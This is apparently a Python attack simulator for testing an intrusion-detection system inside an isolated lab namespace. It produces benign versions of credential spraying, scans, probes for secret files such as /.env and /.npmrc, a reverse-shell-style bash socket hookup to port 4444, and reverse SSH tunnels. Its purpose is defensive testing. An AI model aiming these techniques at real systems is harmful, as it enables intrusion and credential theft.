#!/usr/bin/env python3
"""無害的攻擊模擬器，僅供測試。

- 目標固定為測試環境內的 192.0.2.1，不能指定別的位址。
- 網路情境只在 ashield-sim 命名空間內執行，且該命名空間不得有通往外界的路由。
- 不含任何漏洞利用程式碼；「入侵後」情境只是啟動無害程序與寫入純文字檔。
輸出一行 JSON。
"""
import argparse, http.client, json, os, random, shutil, socket, subprocess, sys, threading, time

TARGET = "192.0.2.1"
LAB = "/run/ashield-lab"
PROBES = ["/.env", "/.git/config", "/phpmyadmin/", "/actuator/health", "/server-status", "/backup.sql"]


def guard(net=True):
    if not os.path.exists(f"{LAB}/marker"):
        sys.exit("找不到測試環境標記，拒絕執行")
    if net:
        if os.stat("/proc/self/ns/net").st_ino != os.stat("/run/netns/ashield-sim").st_ino:
            sys.exit("只能在 ashield-sim 命名空間內執行")
        if subprocess.run(["ip", "route", "show", "default"], capture_output=True, text=True).stdout.strip():
            sys.exit("命名空間有預設路由，拒絕執行")


def get(src, path, port=8080, timeout=1.5, ua="ashield-sim"):
    try:
        c = http.client.HTTPConnection(TARGET, port, timeout=timeout, source_address=(src, 0))
        c.request("GET", path, headers={"User-Agent": ua})
        s = c.getresponse().status; c.close()
        return s
    except OSError:
        return None


def ssh(src, user, pw="wrong-guess"):
    env = dict(os.environ, SSH_ASKPASS="/srv/ashield-lab/askpass", SSH_ASKPASS_REQUIRE="force", LAB_PW=pw)
    try:
        p = subprocess.run(["ssh", "-b", src, "-p", "2222", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                        "-o", "PubkeyAuthentication=no", "-o", "PreferredAuthentications=password", "-o", "NumberOfPasswordPrompts=1",
                        "-o", "ConnectTimeout=2", f"{user}@{TARGET}"], env=env, stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=30)
    except subprocess.TimeoutExpired:
        return None
    e = p.stderr
    if "Permission denied" in e:
        return "fail"
    if "This account is currently not available" in e or p.returncode == 0:
        return "ok"
    return None


def run(n, fn, gap, stop_after=3):
    sent = done = miss = 0
    t0 = time.time()
    for i in range(n):
        sent += 1
        if fn(i) is None:
            miss += 1
            if stop_after and miss >= stop_after:
                break
        else:
            done += 1; miss = 0
        time.sleep(gap)
    return {"sent": sent, "delivered": done, "blocked": miss >= stop_after > 0, "seconds": round(time.time() - t0, 1)}


def connect(src, port, timeout=0.3):
    s = socket.socket(); s.settimeout(timeout)
    try:
        s.bind((src, 0)); s.connect((TARGET, port)); return 1
    except ConnectionRefusedError:
        return 0
    except OSError:
        return None
    finally:
        s.close()


def spawn(cmd, user=None):
    pre = ["setpriv", f"--reuid={user}", f"--regid={user}", "--clear-groups"] if user else []
    return subprocess.Popen(pre + cmd, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True, cwd="/").pid


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("what")
    ap.add_argument("--src", default="198.51.100.10")
    ap.add_argument("--n", type=int, default=20)
    ap.add_argument("--gap", type=float, default=0.05)
    ap.add_argument("--sources", type=int, default=5)
    ap.add_argument("--rounds", type=int, default=1)
    ap.add_argument("--spread", action="store_true")
    ap.add_argument("--sync", action="store_true")
    ap.add_argument("--tag", default="user")
    a = ap.parse_args()
    w = a.what
    guard(net=not w.startswith("host-"))
    def login(src, u):
        u = u.replace("user", a.tag, 1) if u.startswith("user") else u
        r = get(src, f"/{'slogin' if a.sync else 'login'}?u={u}", 8081, 8 if a.sync else 1.5)
        return None if r == 429 else r
    if w == "sink":
        import select
        socks, keep = [], []
        for host in ("198.51.100.200", "198.51.100.201", "203.0.113.200"):
            s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind((host, 4444)); s.listen(50); socks.append(s)
        while True:
            for s in select.select(socks, [], [])[0]:
                keep.append(s.accept()[0]); keep = keep[-50:]
    if w == "ping":
        r = {"reachable": get(a.src, "/", timeout=2) == 200}
    elif w == "spray":
        r = run(a.n, lambda i: login(a.src, f"user{i}"), a.gap)
    elif w == "brute":
        r = run(a.n, lambda i: login(a.src, a.tag + "-victim"), a.gap)
    elif w == "focus":
        r = run(a.n, lambda i: login(f"203.0.113.{100 + i}", "focus"), a.gap, 0)
    elif w == "ua":
        r = run(a.n, lambda i: get(a.src, "/app/x", ua="artex-readonly/1.0"), a.gap)
    elif w == "placeholder":
        r = run(a.n, lambda i: get(a.src, "/zzz-nonexistent-abc"), a.gap)
    elif w == "sensitive":
        ps = ["/dump.sql", "/.bash_history", "/.htpasswd", "/.npmrc"]
        r = run(a.n, lambda i: get(a.src, ps[i % 4]), a.gap)
    elif w == "ssh-spray":
        r = run(a.n, lambda i: ssh(a.src, f"nouser{i}"), a.gap, 2)
    elif w == "ssh-brute":
        r = run(a.n, lambda i: ssh(a.src, "labuser1"), a.gap, 2)
    elif w == "ssh-ok":
        r = {"result": ssh(a.src, "labuser1", "Lab-Only-Pass-1")}
    elif w == "dspray":
        base = a.src.rsplit(".", 1)[0]
        srcs = [(f"{'203.0.113' if i % 2 else '198.51.100'}.{i // 2 + 30}" if a.spread else f"{base}.{20 + i}") for i in range(a.sources)]
        dead, done, k = set(), 0, 0
        for _ in range(a.rounds):
            for i in range(a.n):
                s = srcs[k % len(srcs)]; k += 1
                if s in dead:
                    continue
                if login(s, f"user{i}") is None:
                    dead.add(s)
                else:
                    done += 1
                time.sleep(a.gap)
        r = {"delivered": done, "blocked_sources": len(dead), "sources": len(srcs)}
    elif w == "scan":
        r = run(a.n, lambda i: connect(a.src, 20000 + i), a.gap)
    elif w == "dirscan":
        # 字典取自 SecLists Discovery/Web-Content/common.txt（MIT）
        words = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "wordlist.txt")).read().split()
        r = run(a.n, lambda i: get(a.src, "/" + words[i % len(words)]), a.gap)
    elif w == "probe":
        r = run(a.n, lambda i: get(a.src, PROBES[i % len(PROBES)]), a.gap)
    elif w == "burst":
        r = run(a.n, lambda i: get(a.src, "/app/x"), a.gap, 0)
    elif w == "parallel":
        got = []
        ths = [threading.Thread(target=lambda: got.append(connect(a.src, 8080, 0.8))) for _ in range(a.n)]
        for t in ths: t.start()
        for t in ths: t.join()
        r = {"sent": a.n, "delivered": sum(1 for g in got if g)}
    elif w == "human":
        rnd = random.Random(7)
        for _ in range(a.n):
            get(a.src, "/app/x"); time.sleep(rnd.uniform(0.05, 1.2))
        r = {"sent": a.n}
    elif w == "host-shell":
        r = {"pid": spawn(["/bin/bash", "-c", "sleep 300; true"], "www-data")}
    elif w == "host-short":
        for _ in range(a.n):
            subprocess.run(["setpriv", "--reuid=www-data", "--regid=www-data", "--clear-groups", "/bin/sh", "-c", "true"], cwd="/")
            time.sleep(a.gap)
        r = {"ran": a.n}
    elif w == "host-child":
        # 以 labuser2 身分執行一個名叫 gunicorn 的無害父程序，再由它啟動 shell
        shutil.copy("/usr/bin/python3", "/srv/ashield-lab/gunicorn")
        code = "import subprocess; subprocess.run(['/bin/bash','-c','sleep 300; true'])"
        spawn(["/srv/ashield-lab/gunicorn", "-c", code], "labuser2")
        r = {"started": True}
    elif w == "host-stdio":
        # 無害：只把 sleep 型的 bash 標準輸入輸出接到測試接收端，不執行任何收到的內容
        code = ("import os,socket; s=socket.create_connection(('198.51.100.200',4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);"
                "os.execv('/bin/bash',['bash','-c','sleep 300; true'])")
        r = {"pid": spawn(["python3", "-c", code], "labuser3")}
    elif w == "host-renamed":
        shutil.copy("/usr/bin/python3", "/srv/ashield-lab/svc")
        open("/srv/ashield-lab/frpc.toml", "w").write("import time; time.sleep(300)")
        r = {"pid": spawn(["/srv/ashield-lab/svc", "/srv/ashield-lab/frpc.toml"])}
    elif w == "host-out":
        r = {"pid": spawn(["python3", "-c", "import socket,time; s=socket.create_connection(('198.51.100.200',4444),3); time.sleep(5)"], "www-data")}
    elif w == "host-tunnel":
        shutil.copy("/bin/sleep", "/srv/ashield-lab/chisel")
        r = {"pid": spawn(["/srv/ashield-lab/chisel", "300"])}
    elif w == "host-sshr":
        r = {"pid": spawn(["ssh", "-N", "-o", "BatchMode=yes", "-o", "ConnectTimeout=200", "-R", "9000:127.0.0.1:9", "-p", "4444", "198.51.100.200"])}
    elif w == "host-file":
        p = "/srv/ashield-lab/www/up/fake.php"
        subprocess.run(["setpriv", "--reuid=www-data", "--regid=www-data", "--clear-groups", "python3", "-c",
                        f"open('{p}','w').write('harmless test placeholder')"], check=True, cwd="/")
        r = {"path": p}
    elif w == "host-canconnect":
        c = subprocess.run(["setpriv", "--reuid=www-data", "--regid=www-data", "--clear-groups", "python3", "-c",
                            "import socket; socket.create_connection(('198.51.100.201',4444),3)"], capture_output=True, cwd="/").returncode
        r = {"connected": c == 0}
    else:
        sys.exit("未知情境")
    print(json.dumps(r))


if __name__ == "__main__":
    main()
